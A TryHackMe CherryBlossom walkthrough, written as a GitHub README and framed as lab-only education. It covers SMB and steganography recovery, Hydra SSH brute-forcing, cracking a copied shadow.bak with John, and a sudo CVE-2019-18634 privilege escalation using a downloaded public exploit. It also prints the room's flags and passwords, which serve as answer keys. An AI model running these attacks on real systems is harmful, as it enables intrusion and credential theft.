# TryHackMe: CherryBlossom — Complete Walkthrough

> **Room:** CherryBlossom  
> **Platform:** TryHackMe  
> **Difficulty:** Use the difficulty shown on the room page  
> **Focus:** SMB enumeration, steganography, nested archives, password auditing, Linux users, and local privilege escalation

This write-up documents the full path I followed to complete the CherryBlossom room. It is written as a learning guide: each stage explains what I checked, why I checked it, what the output meant, and what I learned from mistakes along the way.

**Lab-only notice:** The commands and proof of concept discussed here are for the authorized TryHackMe CherryBlossom target. Do not run them against systems you do not own or have explicit permission to test. The room IP changes between deployments, so replace the example address with the IP assigned by your own room instance.

---

## Table of contents

1. [Repository information](#repository-information)
2. [Room setup and notes](#room-setup-and-notes)
3. [Reconnaissance](#1-reconnaissance)
4. [SMB enumeration and file recovery](#2-smb-enumeration-and-file-recovery)
5. [Steganography: finding the hidden archive](#3-steganography-finding-the-hidden-archive)
6. [Repairing the archive signature](#4-repairing-the-archive-signature)
7. [Opening the first archive](#5-opening-the-first-archive)
8. [Opening the encrypted CherryTree file](#6-opening-the-encrypted-cherrytree-file)
9. [Extracting the embedded wordlists](#7-extracting-the-embedded-wordlists)
10. [Getting the Lily SSH account](#8-getting-the-lily-ssh-account)
11. [Moving from Lily to Johan](#9-moving-from-lily-to-johan)
12. [User flag](#10-user-flag)
13. [Root privilege escalation](#11-root-privilege-escalation)
14. [Flags and recovered credentials](#flags-and-recovered-credentials)
15. [Mistakes and lessons learned](#mistakes-and-lessons-learned)
16. [Tools used](#tools-used)
17. [References and acknowledgements](#references-and-acknowledgements)
18. [Reproducing this repository](#reproducing-this-repository)

---

## Repository information

Suggested GitHub repository settings:

| Field | Value |
|---|---|
| **Repository name** | `TryHackMe-CherryBlossom` |
| **Description** | `Educational TryHackMe CherryBlossom walkthrough covering SMB enumeration, steganography, nested archives, password auditing, SSH lateral movement, and Linux privilege escalation.` |
| **Visibility** | Public, if you are comfortable publishing the flags and passwords below |
| **Topics** | `tryhackme`, `ctf`, `writeup`, `linux`, `smb`, `steganography`, `cherrytree`, `privilege-escalation` |
| **Initial commit title** | `Add complete CherryBlossom walkthrough` |
| **Initial commit description** | `Document the full room path, explain the reasoning behind each stage, record false positives and troubleshooting, and add a small helper script for extracting embedded CherryTree attachments.` |

Suggested short GitHub description:

> A beginner-friendly, step-by-step TryHackMe CherryBlossom walkthrough with command explanations, troubleshooting notes, recovered flags, and a small Python helper script.

## Room setup and notes

The target used during my session was:

```bash
TARGET=10.130.163.109
```

Your room will probably assign a different address. Set `TARGET` to the address shown in your own TryHackMe session before running the commands.

I kept the work in a dedicated directory and separated scan output, extracted files, and screenshots:

```bash
mkdir -p ~/Desktop/THM/CherryBlossom
cd ~/Desktop/THM/CherryBlossom
mkdir -p scans loot screenshots notes
```

I also used a terminal recording with `script -q -a session.log`. A terminal log is useful when writing a report, but check it before publishing: it can contain passwords, flags, IP addresses, and other sensitive lab output. This repository does not include that log.

---

## 1. Reconnaissance

I started with a full TCP port scan:

```bash
sudo nmap -Pn -p- -T4 $TARGET -oN scans/all-ports.txt
```

The open ports were:

| Port | Service | Notes |
|---:|---|---|
| 22/tcp | SSH | OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 |
| 139/tcp | NetBIOS / Samba | SMB service |
| 445/tcp | SMB | Samba 4.7.6-Ubuntu |

Then I ran the default scripts and version detection against the discovered ports:

```bash
sudo nmap -Pn -sC -sV -p22,139,445 $TARGET -oN scans/service-enum.txt
```

### Why this mattered

The SMB ports suggested that a network share might expose files without requiring a normal user account. Instead of attacking SSH immediately, I checked whether SMB allowed anonymous access.

---

## 2. SMB enumeration and file recovery

I listed the SMB shares without providing a username or password:

```bash
smbclient -L //$TARGET/ -N
```

The server exposed an `Anonymous` share. I connected and downloaded `journal.txt`:

```bash
smbclient //$TARGET/Anonymous -N -c 'get journal.txt loot/journal.txt'
```

The file was a large text file containing Base64 data. I decoded it into a separate file instead of overwriting the original:

```bash
base64 --decode loot/journal.txt > loot/journal.png
```

I checked the recovered file:

```bash
file loot/journal.png
pngcheck -v loot/journal.png
```

The decoded file was a valid 1280 × 853 PNG image.

### Lesson

Keep the original download. When a file looks encoded, decode it into a new file so you can always return to the original evidence.

---

## 3. Steganography: finding the hidden archive

I initially examined the PNG with common file-analysis tools:

```bash
exiftool loot/journal.png
binwalk loot/journal.png
zsteg -a loot/journal.png
```

`zsteg` printed many possible file signatures, including OpenPGP and WBStego detections. These results were noisy and most were false positives.

I checked two of the OpenPGP-looking candidates with GPG. One produced an unknown packet version and an implausible packet length; the other was rejected as invalid OpenPGP data. The WBStego-looking result also did not make sense: it advertised a payload of 298,652 bytes, while the relevant prime extraction contained only 31,920 bytes in total. A signature match by itself was not enough to prove that a real hidden object had been recovered.

I also tested a Zlib-looking extraction. Its header had `FDICT` enabled and an external dictionary identifier, but I did not find a matching dictionary in the files collected so far. This was another lead that did not produce the hidden file.

The successful route was to use `stegpy`.

I installed it in a Python virtual environment so that its dependencies would not interfere with the system Python installation:

```bash
python3 -m venv .venv-stegpy
source .venv-stegpy/bin/activate
python -m pip install --upgrade pip
python -m pip install stegpy
```

I checked the command options and extracted the hidden data:

```bash
stegpy --help
stegpy loot/journal.png
```

The tool reported:

```text
File _journal.zip succesfully extracted from loot/journal.png
```

It created `_journal.zip` in the current directory.

### Lesson

Steganography tools use different extraction methods. A long list of possible signatures is not the same as a successful extraction. I should have tested the dedicated extraction tool earlier instead of spending too long investigating noisy `zsteg` detections.

---

## 4. Repairing the archive signature

The extracted file had a misleading extension and signature. `file` identified it as JPEG data, and the first four bytes were:

```text
ff d8 ff d8
```

However, `stegpy` had named the extracted object `_journal.zip`, and the data structure was otherwise a ZIP archive. I copied it first, then restored the standard ZIP local-file-header signature (`50 4b 03 04`, or `PK\x03\x04`) in the copy:

```bash
cp _journal.zip loot/journal-fixed.zip
printf '\x50\x4b\x03\x04' | dd of=loot/journal-fixed.zip bs=1 count=4 conv=notrunc status=none
```

I checked the result:

```bash
file loot/journal-fixed.zip
xxd -l 16 loot/journal-fixed.zip
unzip -l loot/journal-fixed.zip
```

`file` now identified it as ZIP data. The archive contained one file:

```text
Journal.ctz
```

### Why the repair worked

ZIP archives commonly begin with the bytes `PK\x03\x04`. The extracted data had a JPEG-looking prefix in place of that ZIP signature. Restoring the four-byte signature in a copy made the archive recognizable to ZIP tools. I preserved the original extracted file in case the repair had been wrong.

---

## 5. Opening the first archive

I checked the installed tools:

```bash
command -v john
command -v zip2john
find /usr/share/wordlists /usr/share/dict -iname 'rockyou*' 2>/dev/null
```

John the Ripper was installed, and `rockyou.txt` was available, but `zip2john` was not present. Running `zip2john` failed and created an empty `loot/zip.hash`. John then reported that no password hashes were loaded. The problem was the missing converter, not the ZIP file or the wordlist.

I used `fcrackzip` instead:

```bash
sudo apt install fcrackzip
fcrackzip -u -D -p /usr/share/wordlists/rockyou.txt loot/journal-fixed.zip
```

The password found was:

```text
september
```

I verified the password before extracting:

```bash
unzip -t -P september loot/journal-fixed.zip
```

Then I extracted the archive once into its own directory:

```bash
mkdir -p loot/journal-extracted
unzip -P september loot/journal-fixed.zip -d loot/journal-extracted
```

The extracted file was `Journal.ctz`.

---

## 6. Opening the encrypted CherryTree file

I checked the file type:

```bash
file loot/journal-extracted/Journal.ctz
```

It was a 7-Zip archive. The 7-Zip output showed LZMA2 compression and 7zAES encryption. The password used for this inner archive was:

```text
tigerlily
```

I extracted it with:

```bash
mkdir -p loot/ctz-extracted
7z x loot/journal-extracted/Journal.ctz -ptigerlily -oloot/ctz-extracted
```

The result was:

```text
loot/ctz-extracted/Journal.ctd
```

`file` identified it as an XML document. The first flag was visible in the document:

```bash
grep -oE 'THM\{[^}]+\}' loot/ctz-extracted/Journal.ctd
```

**First flag:**

```text
THM{054a8f1db7618f8f6a41a0b3349baa11}
```

---

## 7. Extracting the embedded wordlists

The CherryTree XML contained Base64-encoded attachments. I wrote a small helper script to extract the `<encoded_png ...>...</encoded_png>` blocks and save each decoded attachment into `loot/`.

Run it from the repository root after extracting `Journal.ctd`:

```bash
python3 scripts/extract_attachments.py
```

The script recovered these files:

| Attachment | Size observed | Purpose in this room |
|---|---:|---|
| `cherry-blossom.list` | 99,495 bytes | Custom password list used for the Lily and Johan password checks |
| `darkweb2017-top1000.txt` | 8,160 bytes | Additional wordlist embedded in the journal |
| `twitter-banned.txt` | 3,002 bytes | Additional wordlist embedded in the journal |
| `rockyou-short.txt` | 4,011 bytes | Short wordlist embedded in the journal |

The custom list contained 9,923 lines:

```bash
wc -l loot/cherry-blossom.list
head loot/cherry-blossom.list
```

### What the script does

1. Reads `Journal.ctd` as text.
2. Finds each `encoded_png` element with its filename and Base64 body.
3. Removes whitespace from the Base64 body and decodes it.
4. Writes the decoded bytes to a file in `loot/`.

The script is intentionally short and is included at [`scripts/extract_attachments.py`](scripts/extract_attachments.py).

---

## 8. Getting the Lily SSH account

I checked that Hydra was installed:

```bash
command -v hydra
```

Then I used the custom list extracted from the journal against the room's SSH service:

```bash
hydra -l lily -P loot/cherry-blossom.list -t 4 -f -I ssh://$TARGET
```

Hydra found a valid pair:

```text
username: lily
password: Mr.$un$hin3
```

I connected over SSH:

```bash
ssh lily@$TARGET
```

Once logged in, I verified the account:

```bash
whoami
id
hostname
```

The account was `lily` on the host `cherryblossom`.

### Why `sudo -l` failed for Lily

Running `sudo -l` as Lily returned `Permission denied` when trying to execute `/usr/bin/sudo`. Later, checking the file permissions explained why:

```text
-rwsr-x--- 1 root devs ... /usr/bin/sudo
```

Only root and members of the `devs` group could execute that file. Lily was not in `devs`, so she could not run sudo at all. This was a file-permission restriction, not simply a wrong sudo password.

---

## 9. Moving from Lily to Johan

While logged in as Lily, I inspected the backup directory:

```bash
ls -lah /var/backups
ls -l /var/backups/shadow.bak
```

The `shadow.bak` file was readable by all users (`-r--r--r--`). That exposed password hashes for local accounts. I copied the backup to my local machine:

```bash
scp lily@$TARGET:/var/backups/shadow.bak loot/shadow.bak
```

I extracted only Johan's line into a separate file:

```bash
grep '^johan:' loot/shadow.bak > loot/johan.hash
```

The hash began with `$6$`, which identifies SHA-512 crypt in the Linux shadow format. I used John with the custom wordlist:

```bash
john --wordlist=loot/cherry-blossom.list loot/johan.hash
john --show loot/johan.hash
```

John recovered:

```text
username: johan
password: ##scuffleboo##
```

I returned to the existing SSH session and switched users:

```bash
su johan
```

I verified the account and group membership:

```bash
whoami
id
```

The output showed that Johan belonged to the `devs` group:

```text
uid=1001(johan) gid=1001(johan) groups=1001(johan),1003(devs)
```

This explained why Johan could execute `/usr/bin/sudo` while Lily could not. Johan still was not authorized to run ordinary sudo commands, but the group membership gave him access to the vulnerable SUID sudo binary.

---

## 10. User flag

As Johan, I read the user flag:

```bash
cat ~/user.txt
```

**User flag:**

```text
THM{cb064113d54e24dc84f26b1f63bf3098}
```

---

## 11. Root privilege escalation

### 11.1 Identify the sudo build

As Johan, I checked the installed sudo version and the binary permissions:

```bash
sudo --version | head -n 1
dpkg-query -W -f='${Version}\n' sudo
ls -l /usr/bin/sudo
```

The target reported:

```text
Sudo version 1.8.21p2
Package version: 1.8.21p2-3ubuntu1
-rwsr-x--- 1 root devs ... /usr/bin/sudo
```

The package version was older than the Ubuntu 18.04 fixed version for CVE-2019-18634 (`1.8.21p2-3ubuntu1.2`). The vulnerability is relevant only when the `pwfeedback` option is enabled. The Ubuntu security notice explains that the issue affects sudo's handling of memory when `pwfeedback` is enabled.

### 11.2 Why the first compiled binary did not run

I downloaded the public C proof of concept from the original author's repository and first compiled it normally on my local Ubuntu system:

```bash
wget -O exploit.c https://raw.githubusercontent.com/saleemrashid/sudo-cve-2019-18634/master/exploit.c
gcc -o exploit exploit.c
```

That binary failed on the target with:

```text
GLIBC_2.34 not found
```

The target used glibc 2.27, while my local build expected glibc 2.34. The target also did not have GCC installed, so compiling on the target was not an option for this account.

### 11.3 Build a static binary locally

I rebuilt the same source as a statically linked executable on my own machine:

```bash
gcc -static -O2 -o exploit-bionic exploit.c
```

I checked that it was static:

```bash
file exploit-bionic
ldd exploit-bionic
```

`file` reported `statically linked`, and `ldd` reported `not a dynamic executable`. This avoided the missing target-side GLIBC version dependency.

I copied the binary to the target as Lily:

```bash
scp exploit-bionic lily@$TARGET:/tmp/exploit-bionic
```

Back in the target session, I made sure Lily set the executable bit before switching to Johan:

```bash
chmod 755 /tmp/exploit-bionic
su johan
```

Then, as Johan, I ran the proof of concept:

```bash
cd /tmp
./exploit-bionic
```

The program displayed a sudo password prompt, then returned a root shell. I verified the result:

```bash
id
```

The output included:

```text
uid=0(root) gid=0(root)
```

### 11.4 Root flag

From the root shell:

```bash
cat /root/root.txt
```

**Root flag:**

```text
THM{d4b5e228a567288d12e301f2f0bf5be0}
```

### Technical note about CVE-2019-18634

CVE-2019-18634 is a local privilege-escalation vulnerability in sudo associated with the optional `pwfeedback` setting. Ubuntu's advisory states that the issue occurs when `pwfeedback` is enabled and lists `1.8.21p2-3ubuntu1.2` as the fixed sudo package for Ubuntu 18.04. The room's package was `1.8.21p2-3ubuntu1`, and the supplied PoC succeeded in this lab.

The exploit source is **not included** in this repository. It belongs to its original author and is available from the upstream project linked in [References and acknowledgements](#references-and-acknowledgements). Download it from the original repository, review its license, and only use it inside an authorized lab.

---

## Flags and recovered credentials

<details>
<summary>Show recovered values (spoilers)</summary>

### Flags

| Stage | Flag |
|---|---|
| Journal | `THM{054a8f1db7618f8f6a41a0b3349baa11}` |
| User | `THM{cb064113d54e24dc84f26b1f63bf3098}` |
| Root | `THM{d4b5e228a567288d12e301f2f0bf5be0}` |

### Credentials recovered in the room

| Account / archive | Password |
|---|---|
| First ZIP archive | `september` |
| Encrypted `Journal.ctz` archive | `tigerlily` |
| SSH account `lily` | `Mr.$un$hin3` |
| Local account `johan` | `##scuffleboo##` |

</details>

---

## Mistakes and lessons learned

This section is important because several wrong turns helped me understand how to validate evidence instead of trusting the first tool result.

### 1. Treating every `zsteg` match as real

`zsteg -a` printed many OpenPGP, WBStego, and compressed-data signatures. Most were false positives. I learned to verify a candidate with the format's real parser (`gpg`, archive tools, or a decompressor) and check whether the declared size is possible. A detected signature is a lead, not proof.

### 2. Spending too long on the WBStego and Zlib candidates

The WBStego result claimed a much larger payload than the extracted stream could contain. The Zlib-looking candidate required a preset dictionary that I did not have. These checks were useful practice, but they were not the route that recovered the hidden archive. The practical lesson is to keep testing alternative extraction methods instead of becoming attached to one tool's output.

### 3. Typing Python statements directly into Bash

At first I pasted the body of a Python script into the Bash prompt. Bash tried to interpret Python syntax as shell commands and returned syntax errors. The correct method is to run the complete heredoc:

```bash
python3 - <<'PY'
print("This code is being run by Python")
PY
```

The opening line starts Python, and the final `PY` closes the input block.

### 4. Running `zip2john` when it was not installed

The command was missing, so `loot/zip.hash` became an empty file. John correctly reported that it had no hashes to load. I should have checked `command -v zip2john` and the output file size before starting John. `fcrackzip` was available and handled this archive instead.

### 5. Extracting the same ZIP twice

I ran `unzip` twice into the same directory. The second run asked whether to replace the existing file, and I chose rename, creating an unnecessary file called `2`. The cleaner approach is to extract once into a fresh directory and inspect it with `ls`.

### 6. Assuming the `.zip` extension meant the data was a normal ZIP

`file` initially described `_journal.zip` as JPEG because its first bytes were JPEG-like. The extension alone did not establish the actual format. Comparing the bytes, the extraction tool's output, and the archive structure helped identify the damaged ZIP header.

### 7. Confusing file ownership with execution permission

Johan could not change the mode of `/tmp/exploit` because Lily owned it. Lily could change the permissions. The fix was to perform the `chmod` as the owner, then switch back to Johan.

### 8. Compiling against a newer GLIBC than the target had

The normally linked binary built on my newer Ubuntu system required GLIBC 2.34, but the target had GLIBC 2.27. It failed before the exploit could run. Building a static binary locally avoided the runtime dependency. The target did not need a compiler.

### 9. Confusing Lily's sudo restriction with Johan's

Lily could not execute `/usr/bin/sudo` because its permissions allowed only root and the `devs` group. Johan was a member of `devs`, so he could execute sudo, even though he was not listed as an authorized sudo user for ordinary commands. These are two different checks: filesystem permission to execute the binary and sudoers policy permission to run a requested command.

### 10. Small command-line typos

I typed `ld Desktop` instead of `ls Desktop`, and `xit` instead of `exit`. They did not affect the machine, but they are reminders to read shell errors carefully and correct the exact command rather than assuming the environment is broken.

---

## Tools used

| Tool | What I used it for |
|---|---|
| Nmap | Port and service enumeration |
| `smbclient` | Anonymous SMB share enumeration and file download |
| `base64` | Decode `journal.txt` into a PNG |
| `file`, `pngcheck`, `exiftool`, `binwalk` | Identify and inspect files |
| `zsteg` | Initial steganography checks; produced several false positives |
| `stegpy` | Successful extraction of the hidden archive |
| `unzip`, `dd`, `xxd` | Repair and inspect the first ZIP archive |
| `fcrackzip` | Password audit of the first ZIP archive |
| `7z` | Extract the encrypted `Journal.ctz` archive |
| Python 3 | Decode the embedded Base64 attachments |
| Hydra | Check the room's SSH password against the custom wordlist |
| John the Ripper | Audit Johan's SHA-512 crypt password hash |
| `scp`, `ssh`, `su` | File transfer and user access |
| GCC | Build the supplied local privilege-escalation PoC as a static binary |

---

## References and acknowledgements

- [TryHackMe](https://tryhackme.com/) — training platform and CherryBlossom room.
- [Saleem Rashid's CVE-2019-18634 proof-of-concept repository](https://github.com/saleemrashid/sudo-cve-2019-18634) — upstream source of the `exploit.c` file used in the lab. The exploit is third-party code and is not redistributed here.
- [Ubuntu Security Notice USN-4263-1](https://ubuntu.com/security/notices/USN-4263-1) — describes the `pwfeedback` issue and lists the fixed Ubuntu 18.04 sudo package version as `1.8.21p2-3ubuntu1.2`.
- [OpenAdvisories: CVE-2019-18634](https://www.openadvisories.org/vuln/CVE-2019-18634) — additional vulnerability summary and affected-package information.

Thanks to the TryHackMe room authors and the maintainers of the open-source tools used during this exercise.

---

## Reproducing this repository

Clone the repository:

```bash
git clone https://github.com/<YOUR-USERNAME>/TryHackMe-CherryBlossom.git
cd TryHackMe-CherryBlossom
```

The attachment-extraction helper expects the extracted CherryTree XML at `loot/ctz-extracted/Journal.ctd`. It does not download the target file or extract the earlier archives automatically.

To run the helper after reaching that point in the room:

```bash
python3 scripts/extract_attachments.py
```

### Suggested first commit

**Commit title:**

```text
Add complete CherryBlossom walkthrough
```

**Commit description:**

```text
Add an educational walkthrough for the TryHackMe CherryBlossom room. Explain SMB enumeration, Base64 recovery, steganography, archive repair, password auditing, SSH account discovery, and the sudo CVE-2019-18634 lab escalation. Include troubleshooting notes and a small Python script for extracting embedded CherryTree attachments.
```

### Push to GitHub

Create an empty GitHub repository named `TryHackMe-CherryBlossom`, then run:

```bash
git init
git add README.md scripts/extract_attachments.py .gitignore
git commit -m "Add complete CherryBlossom walkthrough"
git branch -M main
git remote add origin https://github.com/<YOUR-USERNAME>/TryHackMe-CherryBlossom.git
git push -u origin main
```

Replace `<YOUR-USERNAME>` with your GitHub username. Review the files before pushing. Do not upload your live terminal log, extracted target files, password hashes, compiled binaries, or any files that are not yours to redistribute.
